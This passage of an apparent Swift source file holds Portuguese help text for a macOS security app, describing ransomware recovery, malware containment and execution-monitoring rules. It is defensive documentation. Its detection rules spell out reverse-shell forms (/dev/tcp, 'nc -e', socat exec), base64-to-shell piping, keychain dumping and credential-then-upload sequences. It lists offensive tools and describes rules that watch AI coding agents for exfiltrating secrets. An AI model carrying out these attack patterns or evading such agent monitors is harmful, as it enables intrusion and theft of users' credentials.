                summary: "Para voltar ao estado anterior à cifragem, o RoamSwitch cria instantâneos locais APFS periodicamente e permite extrair apenas os ficheiros necessários para outro local. Os seus ficheiros atuais nunca são substituídos.",
                details: """
                • Instantâneos prévios: criados por predefinição a cada 6 horas (desligado / 1 / 3 / 6 / 12 / 24 horas), independentemente de qualquer deteção. Um instantâneo criado depois de uma deteção pode já conter ficheiros cifrados.
                • Instantâneos de deteção: também criados quando o guarda de iscos é acionado, mas podem conter ficheiros cifrados e não são recomendados como origem de recuperação.
                • Modo de retenção: enquanto um instantâneo de deteção for o mais recente (até 7 dias), os novos instantâneos prévios e a limpeza dos anteriores ficam em pausa, para que a última geração anterior à cifragem não seja empurrada para fora.
                • Extração: em «Recuperação de ransomware…» no menu, os ficheiros ou pastas do instantâneo recomendado (o prévio mais recente que ainda existe) são copiados para `~/RoamSwitch-Recovered/<ID do instantâneo>/`. Os ficheiros existentes nunca são substituídos e não existe restauro completo do volume. A recuperação é sempre manual.
                • Cópias feitas mesmo antes de uma escrita (cofre): enquanto o cofre está ativado, o conteúdo original dos ficheiros das pastas protegidas (Documentos, Secretária, Imagens, Transferências) é copiado para o cofre mesmo antes de cada reescrita ou eliminação. Quando o espaço livre diminui durante um ataque, o macOS pode eliminar os instantâneos locais (medido numa VM: cerca de 41 segundos após o início de uma reescrita maior do que o espaço livre). Por isso, para recuperar ficheiros, retire-os primeiro das cópias no topo da janela «Recuperação de ransomware…» para `~/RoamSwitch-Recovered/vault/` e retire de um instantâneo os ficheiros que as cópias não abrangem. Os instantâneos são apenas um complemento.
                • Limites: o macOS pode eliminar os instantâneos locais por si só após cerca de 24 horas (mais cedo se houver pouco espaço livre), e uma geração que já não existe não pode ser usada. A extração exige que o RoamSwitch esteja permitido em Acesso Total ao Disco (a criação não).
                • MCP: a ferramenta só de leitura `get_ransomware_recovery_snapshots` mostra a lista e a recomendação (não consegue restaurar nada).
                • Pro: Esta janela (lista e extração de ficheiros) e a ferramenta MCP são funcionalidades Pro. A criação dos snapshots em si funciona também sem Pro.
                • Quando a criação de um instantâneo falha (`tmutil localsnapshot` falha), o motivo aparece na janela «Recuperação de ransomware…» e em lastSnapshotError de `get_ransomware_recovery_snapshots`. Após três falhas seguidas é enviada uma notificação. Desaparece após um sucesso.
                """,
                recommendation: "Mantenha os instantâneos prévios ativados. Se notar danos, corte primeiro a rede e extraia os ficheiros do instantâneo prévio recomendado, não do de deteção."
            ),
            LocalizedEntry(
                id: "feat_runtime_threat_containment",
                title: "Desconexão automática da rede na deteção de malware pelo XProtect (Pro)",
                summary: "No momento em que o XProtect integrado no macOS deteta ou remove efetivamente malware, a rede é cortada com um Air-Gap de emergência. O corte só acontece quando a extensão Endpoint Security do RoamSwitch recebe o evento de deteção ou remoção do XProtect. O bloqueio de uma app não assinada pelo Gatekeeper não corta a rede e não é notificado (fica no histórico de notificações).",
                details: """
                • Origem do sinal: o evento de deteção ou remoção do XProtect, recebido pela extensão Endpoint Security do RoamSwitch (um evento estruturado com o nome do malware, o caminho, a versão das assinaturas e um identificador do incidente). Um evento sem nome de malware não corta a rede. Um incidente corta-a uma vez.
                • Se a extensão não estiver em execução (antes da aprovação, macOS anterior ao 13): a rede não é cortada. Como alternativa, uma subscrição de `/usr/bin/log stream` lê o registo de decisões do Gatekeeper, e uma linha de veredicto do XProtect (com o nome de um malware e um ficheiro) gera uma notificação de gravidade elevada com esse nome e esse ficheiro. Uma única linha do registo nunca corta a rede. Se a extensão estiver em execução, uma linha do registo espera 60 segundos e, se o evento não chegar, gera a mesma notificação.
                • Disparo: só quando chega o evento acima é acionada a contenção Air-Gap (incluindo desligar o rádio Wi-Fi), independentemente do nível de confiança da rede.
                • Diferença em relação ao Gatekeeper: eventos quotidianos do Gatekeeper, como bloquear uma compilação não assinada do próprio programador, não são notificados e ficam apenas no histórico de notificações.
                • Consistência: partilha a mesma lógica de classificação da Auditoria de registos de segurança do Mac manual.
                • É uma contenção imediata após a deteção, não um bloqueio antes da execução.
                • Predefinição: ativa-se automaticamente na primeira ativação da Pro (com um aviso único de que a desconexão automática está ativa). O estado está disponível através da ferramenta MCP `get_runtime_threat_status`; teste com «Simulação de Air-Gap por deteção de malware (teste)». A extensão Endpoint Security usada tem de estar aprovada em Definições do Sistema.
                """,
                recommendation: "Mantenha-a ativa como defesa automática ligada ao próprio motor anti-malware da Apple. Executar frequentemente as suas próprias apps não assinadas não a irá acionar, porque um simples bloqueio do Gatekeeper nunca corta a rede."
            ),
            LocalizedEntry(
                id: "feat_clickfix_guard",
                title: "Defesa ClickFix — bloqueio automático ao detetar comandos suspeitos no Terminal (Pro, desligada por predefinição)",
                summary: "Deteta no histórico da shell a técnica ClickFix, em que uma falsa página de verificação ou de erro o induz a colar e executar você mesmo um comando, e corta a rede para travar um ataque de várias etapas em curso.",
                details: """
                • Vigiado: apenas as linhas recentemente adicionadas a `~/.zsh_history` e `~/.bash_history` (o histórico existente é ignorado).
                • Padrões: (1) frases conhecidas de reverse shell (partilhadas com a verificação de assinatura estática), e (2) dupla indireção que canaliza conteúdo descodificado em Base64 diretamente para uma shell ou para o `osascript`. Um simples `curl ... | bash`, como o usado por instaladores legítimos como o Homebrew, é deliberadamente não assinalado.
                • Resposta: contenção Air-Gap (o Wi-Fi não é desligado), restaurada automaticamente no máximo em 10 minutos. A notificação recomenda verificar o seu porta-chaves, as palavras-passe guardadas no navegador e as suas carteiras de criptomoedas.
                • Exceção para instalador conhecido: se o URL no comando corresponder a um instalador oficial conhecido (rustup, Docker, Homebrew, uv/astral, deno, bun ou nvm), é enviado apenas um alerta informativo (ℹ️) em vez de cortar a rede, para que uma instalação normal de um programador não ative o Air-Gap por engano.
                • Porquê depois do facto: quando uma linha aparece no histórico, o comando já foi executado, mas cortar a rede de imediato ainda pode travar uma segunda descarga em curso, uma ligação de reverse shell ativa, ou uma exfiltração de credenciais em curso.
                • Porque o Gatekeeper não pode impedi-lo: é a sua própria shell legítima a executar exatamente o que escreveu, pelo que nada no processo em si parece invulgar.
                • Complemento: a proteção da área de transferência (feat_secret_leak_auditor) intercepta o comando no momento da cópia, cobrindo as colagens no Editor de Scripts, Spotlight, e outros locais além do Terminal.
                • Desligada por predefinição: um corte automático da rede motivado por uma heurística relativamente nova, sendo por isso opcional.
                • Quando deteta: com as predefinições do zsh, um comando só é escrito no ficheiro de histórico quando a shell termina, por isso só é detetado depois de fechar o separador do Terminal (medido; o ficheiro por sessão `~/.zsh_sessions/*.historynew` que o Terminal prepara também fica vazio enquanto a shell corre). Adicionar `setopt INC_APPEND_HISTORY` a `~/.zshrc` permite detetar logo após a execução. Este limite aparece no diálogo de ativação, no item do menu e nas notas de `get_guard_status`.
                • Verificação antes de colar e definição de escrita imediata: quando ativa, também verifica o que copia (observa apenas o contador de alterações da área de transferência e lê o texto quando muda; o texto não é guardado e uma notificação leva só o nome da regra e os primeiros caracteres). Se o texto puder ser um comando perigoso, é avisado antes de colar, e o botão «Esvaziar a área de transferência» da notificação limpa-a. Nada é esvaziado nem isolado automaticamente, porque o comando ainda não foi executado. A partir do macOS 15.4, uma app precisa de permissão para ler a área de transferência; sem ela nada é lido e o estado indica «A verificação da área de transferência não está permitida». Para o atraso do histórico, o item de menu «Adicionar a ~/.zshrc a definição de escrita imediata do histórico…» adiciona `setopt INC_APPEND_HISTORY` com o seu consentimento (mostra a linha e o ficheiro, copia ~/.zshrc para ~/.zshrc.roamswitch-backup antes de escrever e pode ser anulado).
                """,
                recommendation: "Considere ativá-la se receia ser enganado por falsas páginas de erro ou verificações para executar comandos."
            ),
            LocalizedEntry(
                id: "feat_exec_recorder",
                title: "Registo de execução de processos (eslogger, apenas notificação, Pro, desativado por predefinição)",
                summary: "Regista os programas que arrancam neste Mac através da extensão Endpoint Security do RoamSwitch (ou, se não puder ser usada, do /usr/bin/eslogger da Apple; macOS 13+) e avisa quando um arranque corresponde a uma combinação suspeita. Nunca bloqueia uma execução nem corta a rede; o registo fica neste Mac.",
                details: """
                • Como funciona: o auxiliar privilegiado analisa as linhas (JSON) dos arranques de processos. Vêm de uma de duas fontes e só uma funciona de cada vez. Enquanto a extensão Endpoint Security do RoamSwitch (RoamSwitchESClient) executa o seu cliente (a extensão está aprovada e tem Acesso completo ao disco), o auxiliar lê as linhas que ela escreve, na forma do eslogger. Caso contrário, executa o eslogger do macOS (`/usr/bin/eslogger exec fork exit`) como processo filho e lê a sua saída. Verifica o estado a cada cinco segundos e muda sozinho. Em ambos os casos é observação a posteriori, não bloqueio antes da execução (isso é outra função).
                • Registo dos processos que abrem ficheiros (opcional, desativado por predefinição, opção deste gravador): a notificação indica o processo que leu um ficheiro de credenciais isco ou escreveu no ficheiro de definições de um agente de IA ou num local de arranque automático (PID, pai, comando, assinatura). O auxiliar executa para isso mais dois eslogger, um para `open` e outro para `create rename unlink clone copyfile truncate`. O eslogger não consegue filtrar por caminho e o `open` comunica todos os ficheiros que o Mac abre; por isso o auxiliar apenas procura em cada linha os caminhos vigiados, entrega as poucas linhas que coincidem ao analisador isolado numa sandbox e descarta o resto de imediato. Só ficam guardados, em memória durante cerca de três minutos, os eventos que tocam nos ficheiros vigiados; nada é escrito no disco nem enviado. Consome CPU: o de `open` usou cerca de 5 % de um núcleo na medição com utilização normal; o de criações, mudanças de nome e eliminações recebe muito menos eventos e quase não acrescenta carga. O auxiliar mede cada um em separado e, se a média de cinco minutos de um se mantiver acima do seu limite, pára só esse durante 15 minutos, depois 1 hora e depois 6 horas. O limite é 12 % de um núcleo para o `open` (alterável na janela «Registo de execução de processos») e 3 % para o outro. O estado e a carga medida aparecem na janela «Registo de execução de processos». A permissão de Acesso completo ao disco é a mesma deste gravador. Quando não é possível indicar o processo, a notificação diz porquê (desativado, em pausa por carga, ainda não iniciado, não em execução). Enquanto a extensão funciona, o lado da escrita e o lado `open` são decididos em separado e cada um lê do cliente da extensão, que só passa os eventos dos caminhos a vigiar (uma regra que procura um nome aplica-se a `open` só sob as pastas pessoais, /Volumes e /private/tmp). O limite mede-se pelo tempo de CPU que a extensão gasta nessa gravação (o custo do lado do kernel não está incluído).
                • Requisitos: macOS 13 ou posterior e o RoamSwitch permitido em Acesso completo ao disco. Sem ele, a janela mostra «Registo de execução indisponível: permita o RoamSwitch em Acesso Total ao Disco (se não constar, adicione /Applications/RoamSwitch.app com «+»)» (ou que o eslogger não foi encontrado) e nada mais é feito; não há recurso a sondagem constante. Os eventos anteriores à ativação ou ao arranque do auxiliar não são registados. A via da extensão precisa de duas coisas e só funciona quando existem ambas: (1) em Definições do Sistema → Geral → Início de sessão e extensões, ativar «RoamSwitchESClient» em «Extensões de segurança em pontos terminais» (requer a palavra-passe de um administrador; só com a aprovação, falta o Acesso completo ao disco); (2) em Definições do Sistema → Privacidade e segurança → Acesso completo ao disco, ativar «com.tetsuharu.RoamSwitch.ESClient.systemextension» (a linha própria da extensão, que aparece sozinha na lista depois da aprovação; requer a palavra-passe de um administrador e começa a funcionar cerca de um minuto depois); com o eslogger, é o RoamSwitch (a linha da app) que tem de ser permitido. Enquanto a extensão não puder ser usada, o registo passa pelo eslogger e a janela mostra o motivo.
                • Regras de correlação (apenas notificam, silenciosas por predefinição, cada uma com ID estável e técnica MITRE ATT&CK): shell ou interpretador de scripts iniciado diretamente por um navegador, Office ou aplicação de correio (exec.shell_from_app, T1059); binário não assinado ou com assinatura ad hoc executado a partir de /tmp, /private/var/tmp, a pasta temporária em /var/folders, /Users/Shared ou com o atributo de quarentena (exec.untrusted_location, T1204.002); one-liner `sh -c` que passa curl/wget para uma shell com um fator agravante como URL com IP direto, base64, eval, verificação TLS desativada ou navegador como processo pai (exec.pipe_to_shell, T1059.004); `osascript -e` que combina do shell script com base64/eval (exec.osascript_obfuscated, T1059.002); `xattr -d com.apple.quarantine` seguido da execução desse ficheiro em 15 minutos (exec.quarantine_stripped_then_exec, T1553.001); binário não assinado ou ad hoc iniciado pelo launchd a partir de um LaunchAgent/LaunchDaemon escrito nas últimas 24 horas (exec.launchd_untrusted_binary, T1543.001/.004); `security find-generic-password -w` ou `dump-keychain` sob um ancestral que não é uma shell nem está assinado pela Apple (exec.keychain_access, T1555.001); um interpretador simples que não o osascript a executar uma linha `-c`/`-e`/`-Command` que combina base64/eval com uma transferência ou uma chamada semelhante a exec (exec.interpreter_inline_obfuscated, T1059); um binário não assinado pela Apple executado com DYLD_INSERT_LIBRARIES definido (exec.dyld_insert_libraries, T1574.006); `tmutil deletelocalsnapshots`/`thinlocalsnapshots` executado por algo que não é o próprio RoamSwitch nem um processo da Apple (exec.ransomware_recovery_tampering, T1490); uma linha de comandos que indica diretamente um ficheiro de credenciais isco colocado pelo RoamSwitch (como ~/.aws/credentials ou ~/.env.backup, reconhecido pela marca no conteúdo; os ficheiros reais nunca correspondem e as leituras através de uma biblioteca ficam para a vigilância de honeytokens) (exec.honeytoken_path, T1552.001). Mais duas regras visam ferramentas de ataque conduzidas por scripts ou agentes de IA (como o backend HexStrike AI): um processo que procura com which/type 8 ou mais ferramentas de testes de intrusão distintas em 30 segundos (exec.offensive_tool_inventory, T1595), e um ambiente de execução de scripts ou um agente de programação com IA que inicia 3 ou mais ferramentas distintas desse tipo em 2 minutos (exec.offensive_tool_burst, T1595). Se uma pessoa escrever os mesmos comandos num terminal, não é assinalado. Um simples `curl | sh` escrito no Terminal não é assinalado de propósito. Também é assinalada uma reverse shell ou bind shell escrita numa linha de comandos `sh -c`, ou num nc, ncat ou socat iniciado diretamente (exec.reverse_shell_argv, T1059.004): um redirecionamento /dev/tcp ou /dev/udp que transporta uma shell, um pipe mkfifo ligado a nc, telnet, openssl s_client ou ssh, `nc -e <shell>`, socat com exec:<shell>, ou openssl s_client encaminhado por pipe para uma shell. Uma simples verificação de porta como `echo > /dev/tcp/host/22` e texto que apenas menciona estes comandos não são assinalados.
                • Shell iniciada por uma conta de serviço (exec.shell_from_service, T1505.003): é enviada uma notificação quando um processo de serviço web ou de aplicação (httpd, nginx, php-fpm, java, tomcat, gunicorn, uwsgi, node e semelhantes), em execução com uma conta de serviço (`_www` para o Apache que vem com o macOS, `www` para o MacPorts, etc.), inicia diretamente uma shell (sh, bash, zsh, etc.) ou um comando de uma linha de python, perl, ruby ou node (-c / -e). É a forma como uma web shell executa um comando. Têm de coincidir a conta e o processo de serviço, por isso um servidor de desenvolvimento com a sua própria conta, apachectl, brew services e cron não geram notificação. Para adicionar contas, execute `defaults write com.tetsuharu.RoamSwitch RoamSwitch.ExecRule.ServiceUsers "nome,nome"` e reinicie a app, ou desative e volte a ativar o registo de execução de processos (a definição só acrescenta à lista; `_www` mantém-se). As contas de bases de dados como `_mysql` e `_postgres` não estão na lista integrada, porque uma base de dados inicia shells por si própria (archive_command, por exemplo). Uma web shell que executa código dentro do processo do servidor web sem iniciar um programa não é vista. Quando o RoamSwitch perguntar depois por «Uma definição de deteção foi alterada fora da app», prima «Usar a alteração»; até lá, mantém-se o valor anterior.
                • Dados que saem do Mac a partir de um agente de código com IA (exec.agent_sensitive_send e exec.agent_sensitive_then_send, T1048): é enviada uma notificação quando um programa de transferência iniciado sob um agente de código com IA (claude, codex, gemini, opencode, aider, goose, cursor-agent, openclaw, qwen, crush) envia um ficheiro que não deve sair do Mac (chaves SSH e da cloud, ficheiros .env, os ficheiros de início de sessão do próprio agente, dados do navegador, histórico da shell; .env.example, chaves públicas e ficheiros .pem não contam), ou leva um argumento que parece um segredo. Os programas são curl e wget com corpo ou envio, scp, sftp, rsync, rclone, s3cmd, mc, aws s3 cp/mv/sync para s3:// e aws s3api put-object, gsutil e gcloud storage para gs://, az storage blob upload, nc, ncat, socat, telnet e ftp. Enviar um ficheiro tem gravidade alta (faixa de notificação); um valor com aspeto de segredo isoladamente tem gravidade média (apenas registo). A segunda regra (média) dispara quando um comando sob o mesmo agente leu um ficheiro desse tipo e nos 5 minutos seguintes houve um envio, mesmo que o envio não nomeie nenhum ficheiro (cat ~/.aws/credentials e depois curl -d @-). Um cabeçalho Authorization não conta como fuga e um curl GET simples não é um envio. Limites: só se veem os comandos que o agente inicia como processos. Não se veem as leituras de ficheiros do próprio agente, o que envia ao fornecedor do modelo, git push nem os ambientes de scripts que abrem o seu próprio socket (python -c, node -e); argumentos divididos ou codificados podem contornar as verificações; um agente cujo nome de processo é node não é reconhecido. Apenas notificação: a rede nunca é isolada.
                • Um túnel ssh sem terminal (exec.ssh_remote_forward, T1572): notificado com gravidade média (esta regra mostra um aviso mesmo em média; nunca ativa um Air-Gap nem um bloqueio de porta) quando o ssh pede um reencaminhamento remoto (-R, RemoteForward) ou dinâmico (-D, DynamicForward) e o processo não tem terminal (o macOS indica que não tem terminal de controlo) ou foi iniciado pelo launchd. Um reencaminhamento remoto abre a alguém de fora um caminho até este Mac, ou à rede por trás dele, pela ligação que o próprio Mac abriu. Uma firewall que só trava as ligações de entrada não o vê. O mesmo ssh -R escrito no Terminal tem terminal e não é notificado. Os reencaminhamentos locais (-L) não estão abrangidos. Limites: os túneis que não são ssh (chisel, frp, ngrok e semelhantes) e um RemoteForward escrito só em ~/.ssh/config (não aparece na linha de comandos) não são vistos por esta regra. Um -R pedido por alguém que entrou neste Mac por SSH não inicia nenhum programa aqui, por isso esta regra não o vê; a Proteção contra anomalias de portas (Pro) avisa-o pela escuta que o processo da sessão (sshd-session) abre, incluindo em 127.0.0.1.
                • A mesma operação repetida várias vezes sob um agente de IA (exec.agent_repeat, T1059; opcional, desativado por predefinição): é enviada uma notificação de gravidade média quando o mesmo tipo de operação é executado muitas vezes em pouco tempo sob um agente de programação com IA. Só se contam ssh, sudo ou doas, curl ou wget para outro anfitrião, a leitura de um ficheiro de credenciais e git push; a mesma operação significa o mesmo programa e os mesmos argumentos, com maiúsculas, espaços e dígitos unificados (`ssh web01` e `ssh web02` são uma só). Conta-se a mesma operação, não uma falha: não se verifica se cada execução funcionou. Para ativar, execute `defaults write com.tetsuharu.RoamSwitch RoamSwitch.ExecRule.AgentRepeat -bool true`; o número (de 3 a 1000, predefinição 6) é `RoamSwitch.ExecRule.AgentRepeatCount` e a janela em segundos (de 30 a 86400, predefinição 600) é `RoamSwitch.ExecRule.AgentRepeatWindowSecs`. Depois reinicie a app, ou desative e volte a ativar o registo de execução de processos. Os ciclos normais, como repetir testes ou compilações, não são contados, mas uma implementação em vários anfitriões ou um ciclo de espera de uma tarefa remota é a mesma operação pelos números e notifica. Apenas notifica; não contém nada. Quando o RoamSwitch perguntar depois por «Uma definição de deteção foi alterada fora da app», prima «Usar a alteração»; até lá, mantém-se o valor anterior.
                • Um programa que não é da Apple é executado com o nome ou o identificador de assinatura de um programa da Apple (exec.name_masquerade, T1036): é notificado quando o identificador de assinatura começa por com.apple. mas o programa não é um binário de plataforma da Apple nem está assinado pela equipa da própria Apple, ou quando um ficheiro com o nome de um processo do sistema (launchd, WindowServer, ...) é executado fora das localizações do sistema (high se não estiver assinado ou tiver assinatura ad hoc, caso contrário medium). Não é avaliado nas pastas do sistema, em /Applications, /usr/local nem /opt/homebrew.
                • Repetições: uma deteção com a mesma regra, o mesmo programa e o mesmo processo pai não volta a ser notificada durante cinco minutos depois da primeira. Continua a ser registada e entra na cronologia de incidentes com a indicação «(repetição da mesma deteção em menos de 5 minutos; não notificada)». Nesses cinco minutos guardam-se até 20 repetições da mesma deteção.
                • Alertas: uma notificação (Pro) e uma entrada na cronologia de incidentes (origem execRecorder, ação «apenas notificação»). Um alerta nunca ativa por si só o air-gap nem qualquer outro isolamento.
                • Armazenamento: JSON Lines segmentado em /Library/Application Support/RoamSwitch/exec_log (legível apenas por root: 0700/0600, porque as linhas de comandos podem conter segredos; a app, o visualizador e o servidor MCP leem apenas através do helper privilegiado), 200 MB / 14 dias por predefinição (alterável; as últimas 72 horas são mantidas até 4 vezes o tamanho enquanto o disco tiver mais de 5% e 1 GB livres), rotação segura contra falhas. Os segmentos são encadeados por hash para detetar segmentos eliminados, editados ou truncados («Verificar cadeia»); deteta adulterações, mas não as impede. As variáveis de ambiente nunca são registadas, mas os argumentos da linha de comandos podem conter segredos.
                • Controlo de carga: fila limitada que descarta as linhas mais antigas em caso de sobrecarga (contadas e mostradas), reinícios com espera exponencial e, ao desligar, o eslogger é totalmente parado.
                • A lista de ferramentas de ataque de exec.offensive_tool_inventory e exec.offensive_tool_burst inclui agora chisel, ligolo, ligolo-ng, suo5, stowaway, iox, venom, mimikatz, certipy, rubeus, kerbrute, bloodhound, sharphound, sliver, havoc, godzilla, behinder, antsword, weevely, fscan, gogo, ehole, oneforall, ksubdomain, dnsx, subzy, tlsx, cdncheck e as ferramentas impacket. frp, nps, ngrok e ssh ficam de fora porque se usam todos os dias. exec.offensive_tool_burst abrange agora também programas cujo executável está em /Users, /tmp, /private/tmp, /var/folders e locais semelhantes (agentes escritos em Go ou Rust que executam eles próprios as ferramentas). Um programa iniciado a partir de um terminal, ssh ou login continua excluído.
                • Visualização e exportação: menu → Proteção contra malware → «Registo de execução de processos…» (pesquisa, árvore de processos, exportação para JSON Lines). Ferramentas MCP `search_exec_events` e `get_process_tree` (Pro, só de leitura). Segurança da saída: os caminhos, argumentos e IDs de assinatura dos processos podem ser controlados por um atacante, pelo que as ferramentas removem caracteres de controlo, limitam cada cadeia a 300 caracteres, mascaram como **** os formatos de segredos conhecidos e os valores de opções com nome secreto, e acrescentam após o JSON um segundo bloco de texto que os identifica como dados externos não fiáveis. O texto de pesquisa (`query`) também é comparado apenas com a linha de comandos já mascarada (um valor mascarado nunca pode ser encontrado pesquisando), tem de ter pelo menos 3 caracteres e as pesquisas de texto têm um limite de frequência por sessão, pelo que não é possível sondar um segredo caráter a caráter. O visualizador da própria app pesquisa o seu próprio registo na íntegra.
                """,
                recommendation: "Ative-o se quiser um histórico de execuções para análise de incidentes e permita primeiro o RoamSwitch em Acesso completo ao disco. Trate os alertas como pistas a verificar no registo, não como prova de comprometimento."
            ),
            LocalizedEntry(
                id: "feat_persistence_monitor_guard",
                title: "Monitorizar novos registos de início automático (LaunchAgent / LaunchDaemon) (Pro)",
                summary: "Vigia em tempo real novos registos de LaunchAgent / LaunchDaemon e avisa-o quando um deles inicia diretamente uma shell ou um interpretador de scripts, ou regista um executável com uma assinatura inválida. Avisa também quando surge uma linha suspeita num local que se executa sozinho, como um ficheiro de arranque da shell.",
                details: """
                • Vigiado: `~/Library/LaunchAgents`, `/Library/LaunchAgents` e `/Library/LaunchDaemons` através de FSEvents (anti-ressalto de cerca de 1,5 segundos).
                • Critério: os ladrões de informação recentes conseguem persistência fazendo com que um `/bin/bash` ou `/usr/bin/osascript` validamente assinado pela Apple execute um script oculto em Base64. Como a assinatura do próprio interpretador é válida, qualquer registo que inicie um interpretador puro é tratado como suspeito independentemente da assinatura, e os seus argumentos de script também passam pela verificação de assinatura estática. Executáveis não assinados ou com assinatura inválida também são assinalados. Os invólucros do Homebrew services estão isentos.
                • Apenas deteção: sem a permissão EndpointSecurity, não é possível impedir a escrita do plist. É avaliado e notificado cerca de 1,5 segundos após ser escrito.
                • Também vigiados (locais que se executam sozinhos): ficheiros de arranque da shell (`~/.zshrc`, `~/.zshenv`, `~/.zprofile`, `~/.zlogin`, `~/.zlogout`, `~/.bashrc`, `~/.bash_profile`, `~/.bash_login`, `~/.profile`, `~/.bash_logout`, `~/.config/fish/config.fish`, `~/.config/fish/conf.d/*.fish`, `/etc/zshrc`, `/etc/zshenv`, `/etc/zprofile`, `/etc/zlogin`, `/etc/profile`, `/etc/bashrc`), `~/.ssh/rc` e `/etc/ssh/sshrc`, scripts periódicos (`/etc/periodic/{daily,weekly,monthly}`, `/usr/local/etc/periodic/*`, `/etc/{daily,weekly,monthly}.local`; apenas onde existam), as pastas onde se guardam os hooks do git (`~/.git-templates/hooks`, `~/.config/git/hooks`, os `.git/hooks` das cópias de trabalho até quatro níveis abaixo da pasta pessoal (no máximo 400) e a pasta indicada por `core.hooksPath`; apenas hooks executáveis, nunca `*.sample`; não se procura dentro de Desktop, Documents, Downloads nem Library, exceto nas pastas de projeto que registou; um submódulo ou worktree associado, cujo `.git` é um ficheiro, é seguido até ao verdadeiro diretório git (`.git/modules/<nome>/hooks`, ou o `.git/hooks` do repositório principal que um worktree associado partilha), e uma pasta partilhada é vigiada uma só vez; as cópias de trabalho além da 400.ª não são vigiadas, e então o `get_guard_status` mostra persistenceMonitor como partial e `scopeLimited` como true nos seus readers), os hooks de início e fim de sessão (LoginHook / LogoutHook em `/Library/Preferences/com.apple.loginwindow.plist`) e os scripts de Folder Actions (`~/Library/Scripts/Folder Action Scripts` e `/Library/Scripts/Folder Action Scripts`; o AppleScript compilado é lido com o osadecompile e os pacotes `.scptd` não são lidos). Verificados de 5 em 5 segundos; a primeira passagem só regista o que já existe e não avisa de nada. O `emond` não está coberto.
                • Ficheiros de arranque do Python: também são vigiados os ficheiros que o Python executa por si a cada arranque. São os ficheiros `.pth`, `sitecustomize.py` e `usercustomize.py` nas pastas site do Python e nos ambientes virtuais sob a pasta pessoal (procurados até quatro pastas de profundidade e de novo a cada minuto; Desktop, Documents, Downloads e Library são ignoradas), e o módulo que um ficheiro `.pth` importa da sua própria pasta. Só é assinalado código que lê três ou mais tipos de armazenamento de credenciais, descodifica dados e os executa diretamente, transfere conteúdo e o executa diretamente, ou tem a forma de uma reverse shell; um módulo que esconde as suas cadeias não é visto.
                • Critério (os locais acima): só é assinalada uma linha com a forma de uma reverse shell, de descodificar e executar, de transferir e executar ou de executar um programa de uma pasta temporária (`/tmp`, `/var/folders`, etc.). Uma linha nova normal não é assinalada. Os ficheiros de arranque da shell, o `~/.ssh/rc` e os hooks do git são editados a toda a hora pelo proprietário, pelo que uma linha suspeita que já lá estava não é assinalada de novo, apenas uma nova. Um hook de início ou fim de sessão é assinalado só por estar definido.
                • Predefinição: ativa por predefinição com a Pro. Ative/desative em Proteção contra malware → «Monitorizar novos registos de início automático (LaunchAgent/Daemon) (Pro)».
                """,
                recommendation: "Se receber um alerta de registo desconhecido, examine o plist mostrado na notificação e elimine-o se não o reconhecer. Logo após instalar uma app legítima, normalmente não há problema. Se o aviso for sobre um ficheiro de arranque ou semelhante, verifique a linha mostrada na notificação e elimine-a se não a reconhecer."
            ),
            LocalizedEntry(
                id: "feat_web_worker_crash_guard",
                title: "Vigiar as falhas dos workers do servidor web (Pro)",
                summary: "Avisa-o quando os workers do nginx, do Apache ou do PHP-FPM falham repetidamente em pouco tempo. O processo mestre substitui cada worker, por isso nenhuma outra vigilância o vê.",
                details: """
                • Vigiado: os registos de erros do nginx, do Apache e do PHP-FPM (Homebrew e o integrado no macOS) e qualquer `error_log` indicado na configuração do nginx ou do PHP-FPM. A cada 5 segundos só se leem as linhas acrescentadas desde a última leitura.
                • Critério: três terminações em cinco minutos por um sinal de falha (SIGSEGV, SIGABRT, SIGBUS, SIGILL, SIGFPE). SIGKILL e semelhantes não contam.
                • Apenas notificação: uma vez por servidor por hora; nada é parado nem bloqueado.
                • Por omissão: ativo com Pro.
                • Estado: não há interruptor; começa com a app. O número de registos acompanhados aparece na janela «Definições das regras de web shells…» do menu. Sem nenhum registo para acompanhar (por exemplo, um Mac sem servidor web) nada é vigiado, e webWorkerCrashWatch em `get_guard_status` está off (motivo log_not_found). A notificação é apenas Pro.
                • Rotação dos registos: quando um registo é substituído por outro ficheiro, fica mais curto, ou é esvaziado no lugar e escrito de novo (copytruncate), o conteúdo novo é lido desde o início. Mesmo que, após um copytruncate, tenha voltado a crescer além da posição anterior, um hash dos seus primeiros 256 bytes distingue-o.
                """,
                recommendation: "Reveja o registo de erros com `grep signal` e procure no registo de acessos, às mesmas horas, os pedidos imediatamente antes de cada falha. Verifique também se falta alguma correção de segurança do nginx ou do Apache."
            ),
            LocalizedEntry(
                id: "feat_docker_event_guard",
                title: "Detetar contentores Docker privilegiados e montagens docker.sock (Pro, desligada por predefinição)",
                summary: "Avisa-o, quando um contentor é iniciado, sobre configurações do Docker arriscadas que podem levar a uma fuga do contentor, como contentores iniciados com `--privileged` ou com `/var/run/docker.sock` montado.",
                details: """
                • Como: a cada 20 segundos, `docker ps` encontra apenas os contentores recém-iniciados, e `docker inspect` verifica as suas definições. O formato de deteção é idêntico ao da edição Linux, pelo que ambas as plataformas assinalam as mesmas condições.
                • Apenas notificação: trata-se de uma configuração arriscada, e não de um comprometimento confirmado (um agente de monitorização pode ser executado privilegiado de propósito), pelo que nada é bloqueado automaticamente.
                • Desligada por predefinição: a maioria dos utilizadores não usa Docker, pelo que está desligada mesmo na Pro.
                • Teste: «⚠️ Simulação de deteção de riscos do Docker (Modo de teste)…» verifica o caminho de notificação sem tocar no Docker.
                • Contentores do Exegol (ambiente de pentest): quando um contentor assinalado por modo privilegiado ou outro motivo tem etiquetas `org.exegol.*` ou usa uma imagem oficial do Exegol (`registry.exegol.com/exegol`, `nwodtuhs/exegol`), a notificação acrescenta uma linha a indicá-lo. Ser um contentor do Exegol nunca basta, por si só, para notificar (muita gente inicia-o de propósito).
                • O que não vê: os contentores já em execução ao ativar não são inspecionados. Verifica de 20 em 20 segundos, por isso um contentor que arranca e termina entretanto não é visto. Enquanto o docker não responder (Docker Desktop parado ou não instalado) nada pode ser detetado, e o item do menu mostra ⚠️ e o motivo.
                """,
                recommendation: "Se usar o Docker para desenvolvimento, ative-a para detetar cedo os riscos de fuga do contentor."
            ),
            LocalizedEntry(
                id: "feat_reverse_shell_watch",
                title: "Deteção de shell reverso em tempo real (Pro)",
                summary: "A cada poucos segundos verifica se a entrada e a saída de uma shell ou de um intérprete do utilizador com sessão iniciada são uma ligação TCP de saída para um servidor externo e avisa de uma suspeita de shell reverso. Só Pro, ativada por predefinição.",
                details: """
                • Como abrir: ative ou desative com o item da barra de menus «🐚/✅ Vigiar shells reversos continuamente (Pro)».
